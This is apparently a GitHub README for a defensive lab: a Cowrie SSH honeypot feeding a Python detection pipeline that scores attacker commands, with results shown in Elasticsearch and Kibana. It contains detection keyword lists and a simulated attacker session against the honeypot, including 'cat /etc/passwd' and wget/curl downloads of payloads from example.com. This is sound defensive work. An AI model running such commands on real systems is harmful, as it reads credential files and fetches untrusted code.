# Cowrie Honeypot SIEM Lab
A self-hosted cybersecurity lab that captures attacker activity using the Cowrie SSH honeypot, analyzes attacker behavior with a custom Python detection pipeline, and visualizes security events in Elasticsearch and Kibana.

This project demonstrates the design and implementation of a small-scale Security Operations Center (SOC) monitoring pipeline:

**Attacker → Cowrie Honeypot → Log Collection → Python Analysis Pipeline → Elasticsearch → Kibana Dashboard**

## Project Overview

The goal of this project was to build a complete honeypot monitoring and alerting pipeline from the ground up.

The environment consists of:

- A **Cowrie SSH honeypot server**
- A **Kali Linux attacker machine** used to generate simulated attacker activity
- An **Ubuntu analysis workstation**
- **Elasticsearch** for event storage and search
- **Kibana** for visualization and dashboarding
- A custom **Python ingestion and detection pipeline**
- A **systemd service** to automate log processing

The final system continuously monitors Cowrie logs, identifies attacker commands, categorizes activity, assigns risk scores, and forwards the resulting security events to Elasticsearch for analysis.

## Architecture
![Architecture Screenshot](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Architecture.png)

## Key Features
- SSH honeypot deployment using Cowrie
- Simulated attacker activity from Kali Linux
- Automated Cowrie log collection
- Passwordless SSH authentication for automation
- Scheduled log synchronization using ```cron```
- Custom Python log ingestion pipeline
- Command classification based on attacker behavior
- Session-based risk scoring
- Severity assignment based on cumulative activity
- Elasticsearch event indexing
- Kibana data visualization
- Automated pipeline execution using ```systemd```
- SOC-style dashboards for security monitoring

## Lab Environment
### Honeypot Server
| Component | Configuration |
|-----------|---------------|
|Operating System |Ubuntu Server |
|CPU |2 Cores |
|Memory |4 GB RAM |
|Storage  | 20 GB |
|Honeypot | Cowrie |
|Primary Protocol | SSH |

### Analysis Workstation
| Component | Configuration |
|-----------|---------------|
|Operating System |Ubuntu Desktop |
|CPU |2 Cores |
|Memory |4 GB RAM |
|Storage  | 30 GB |
|SIEM Stack | Elasticsearch + Kibana |
|Analysis | Python |

### Attacker Machine
| Component | Purpose |
|-----------|---------------|
|Kali Linux |Simulated Attacker Activity |
|SSH Client |Connects to Cowrie |
|Command Execution |Generates Honeypot Telemetry |

## 1. Cowrie Honeypot Deployment

The first stage of the project was deploying Cowrie on an Ubuntu Server virtual machine.

Cowrie provides a controlled SSH environment designed to capture and record attacker interaction. Instead of exposing a real production system, the honeypot provides a monitored environment where attacker behavior can be safely observed.

The honeypot was configured with a realistic hostname to make the environment appear more authentic to an attacker.

### Example Connection

```ssh anything@<HONEYPOT_IP> -p 2222```

Once connected, commands entered by the simulated attacker are recorded in Cowrie's JSON log files.

### Example Attacker Activity

```
whoami 
pwd 
cat /etc/passwd 
uname -a
```

Cowrie records information including:

- Source IP address
- Session ID
- Timestamp
- Commands executed
- Authentication activity
- Connection information

**Simulated attacker activity interacting with the Cowrie SSH honeypot:**
![Attacker atcivity in Cowrie SSH honeypot](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Attacker%20Honeypot%20Activity.png)

## 2. Automated Log Collection

Cowrie logs are stored on the honeypot server and synchronized to the analysis workstation.

To automate this process, SSH key-based authentication was configured between the analysis workstation and the honeypot.

The logs are then synchronized using ```rsync```.

Example:

```
rsync -av cowrie@<HONEYPOT_IP>:/home/cowrie/cowrie/var/log/cowrie \
/home/analyst/cowrie-analysis/logs
```

A ```cron``` job runs the synchronization automatically.

Every minute:

Honeypot Logs → Analysis Workstation

This creates a simple collection pipeline where the analysis workstation continuously receives updated Cowrie logs without requiring manual interaction.

**Cowrie logs in the analysis workstation:**
![Cowrie JSON Log File](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Cowrie%20JSON%20Log%20File.png)

## 3. Custom Python Detection Pipeline

The central component of this project is a [custom Python pipeline](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Scripts/cowrie_pipeline.py) that processes Cowrie's JSON logs.

The pipeline:

1. Reads Cowrie JSON events
2. Identifies command execution events
3. Tracks attacker sessions
4. Extracts source IP addresses
5. Classifies attacker commands
6. Assigns risk scores
7. Calculates severity
8. Sends normalized security events to Elasticsearch

## Attack Behavior Classification

Commands are categorized based on the behavior they represent.

### Reconnaissance

Examples:

```
whoami
id
uname
ip a
ifconfig
netstat
ps
pwd
```

### Privilege Escalation

Examples:

```
sudo
su
chmod
chown
```

### Download Activity

Examples:

```
wget
curl
scp
ftp
```

### Persistence

Examples:

```
crontab
systemctl
authorized_keys
.ssh
```

### Privilege Escalation Reconnaissance

Examples:

```
find / -perm
getcap
linpeas
```

## Risk Scoring

Each behavior category contributes to a cumulative session risk score.

| Category | Risk Score |
|----------|------------|
|RECON       |1        |
|DOWNLOAD       |3     |
|PRIVESC      |5      |
|PERSISTENCE  |5  |
|PRIVESC_RECON  |4  |

The cumulative session score is then mapped to a severity level.

| Risk Score |	Severity |
|------------|-----------|
|0–2 |	LOW |
|3–5 |	MEDIUM |
|6–9 |	HIGH |
|10+ |	CRITICAL |

This allows the pipeline to identify not only individual commands, but also the overall behavior of an attacker during a session.

For example, a single ```whoami``` command may represent low-risk reconnaissance. However, a session involving reconnaissance, privilege escalation attempts, downloading tools, and persistence activity can quickly escalate to a critical severity.

## Example Normalized Event

The pipeline converts raw Cowrie activity into structured security events similar to:

```
{
  "@timestamp": "2026-01-01T12:00:00Z",
  "session": "example-session-id",
  "src_ip": "192.0.2.10",
  "command": "sudo -l",
  "category": "PRIVESC",
  "risk_score": 5,
  "severity": "MEDIUM"
}
```

This normalized format makes the events easier to search, visualize, and analyze in Elasticsearch and Kibana.

## 4. Elasticsearch and Kibana

Elasticsearch serves as the storage and search layer for the normalized Cowrie security events.

The project uses a dedicated index:

```
cowrie-alerts
```

The pipeline sends structured events to Elasticsearch using the Python Elasticsearch client.

Kibana is then used to create a data view for the index and provide the visualization layer for the project.

**Kibana Discover showing Cowrie security events:**
![Kibana Discover screenshot](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Kibana%20Discover.png)

## 5. Automated Pipeline Execution

Rather than manually running the Python ingestion script, the pipeline was configured as a [```systemd``` service](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Scripts/cowrie-pipeline.service). 

This provides:

- Automatic startup after reboot
- Continuous execution
- Automatic restart if the process fails
- Centralized service management
- Persistent background operation

The final architecture allows the ingestion pipeline to operate continuously:

**Cowrie Logs → Automated Log Synchronization → Python Detection Pipeline → Elasticsearch → Kibana**

Example service verification:

```
systemctl status cowrie-pipeline.service
```

This allows the system to continue processing attacker activity without manually launching the Python script.

## 6. Kibana Security Dashboard

A SOC-style dashboard was created in Kibana to provide visibility into attacker behavior.

The dashboard includes the following visualizations.

### Total Events Analyzed

Displays the total number of processed security events.

### Events by Severity

Breaks down events by:

- LOW
- MEDIUM
- HIGH
- CRITICAL

This provides a quick overview of the overall threat level observed in the honeypot.

### Most Common Attacker Commands

Displays the most frequently executed commands observed in the environment.

This helps identify common attacker behavior and frequently used tools.

### Detected Attack Categories

Displays the distribution of detected behavior categories:

- RECON
- PRIVESC
- DOWNLOAD
- PERSISTENCE
- PRIVESC_RECON

### Risk Activity Over Time

Displays average risk scores over time.

This helps identify periods of increased attacker activity and potential escalation of behavior.

### Critical Security Events

A filtered table showing critical events, including:

- Source IP
- Command
- Category
- Severity

This provides a focused view of the highest-risk activity detected by the pipeline.

**Final Kibana Dashboard:**
![Kibana Dashboard 1](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Kibana%20Dashboard%201.png)
![Kibana Dashboard 2](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Kibana%20Dashboard%202.png)
![Kibana Dashboard 3](https://github.com/Cyb3rTripp/Cowrie-Honeypot-SIEM-Lab/blob/main/Screenshots/Kibana%20Dashboard%203.png)

## 7. Simulated Attack Scenario

To test the completed pipeline, a simulated attacker session was generated from Kali Linux.

The activity was organized into multiple attack phases.

### Phase 1: Initial Reconnaissance
```
whoami
id
uname -a
pwd
ifconfig
netstat
```

Objective:

Establish context and identify information about the target environment.

### Phase 2: Privilege Escalation Discovery
```
sudo -l
su
chmod
chown
```

Objective:

Search for opportunities to obtain elevated privileges.

### Phase 3: Download Activity
```
wget http://example.com/tool.sh
curl http://example.com/payload
scp tool.sh user@host:/tmp
ftp example.com
```

Objective:

Simulate attempts to retrieve tools or additional payloads.

### Phase 4: Persistence Attempts
```
crontab -l
systemctl
cat ~/.ssh/authorized_keys
ls .ssh
```

Objective:

Simulate attempts to maintain access to the compromised system.

### Phase 5: Privilege Escalation Reconnaissance
```
getcap
linpeas
```

Objective:

Search for additional privilege escalation opportunities.


## End-to-End Test

The completed system was tested by generating attacker activity and verifying that the events traveled through the entire pipeline:

**Kali Linux → Cowrie Honeypot → Cowrie JSON Logs → Automated rsync → Python Detection Pipeline → Risk Classification → Elasticsearch → Kibana Discover → SOC Dashboard**

The final result was a continuously running honeypot monitoring environment capable of:

- Capturing attacker commands
- Tracking attacker sessions
- Classifying attacker behavior
- Assigning risk scores
- Generating severity levels
- Indexing security events
- Visualizing activity in Kibana
- Running automatically after system reboot

## Skills Demonstrated

This project demonstrates hands-on experience with:

### Security Operations

- Honeypot deployment
- Attacker behavior analysis
- Security event monitoring
- Threat classification
- Risk scoring
- Alert severity determination

### Linux

- Ubuntu Server administration
- Ubuntu Desktop administration
- SSH
- SSH key authentication
- systemd
- cron
- File permissions
- Virtual environments
- Service management

### Security Tools

- Cowrie
- Kali Linux
- Elasticsearch
- Kibana

### Programming and Automation

- Python
- JSON parsing
- Elasticsearch API integration
- Automated log processing
- Session tracking
- Event normalization

### SIEM and Detection Engineering

- Log ingestion
- Data normalization
- Detection logic
- Event categorization
- Risk scoring
- Dashboard development

## Conclusion

This project demonstrates the development of a complete security monitoring pipeline from raw attacker interaction to analyst-facing visualization.

The final system captures activity from a Cowrie SSH honeypot, synchronizes logs to an analysis workstation, processes attacker behavior using custom Python detection logic, assigns risk and severity values, stores the resulting events in Elasticsearch, and presents the data through a Kibana SOC dashboard.

The project was designed to demonstrate practical skills in:

**Linux administration → Honeypot deployment → Log collection → Detection engineering → SIEM ingestion → Security visualization**
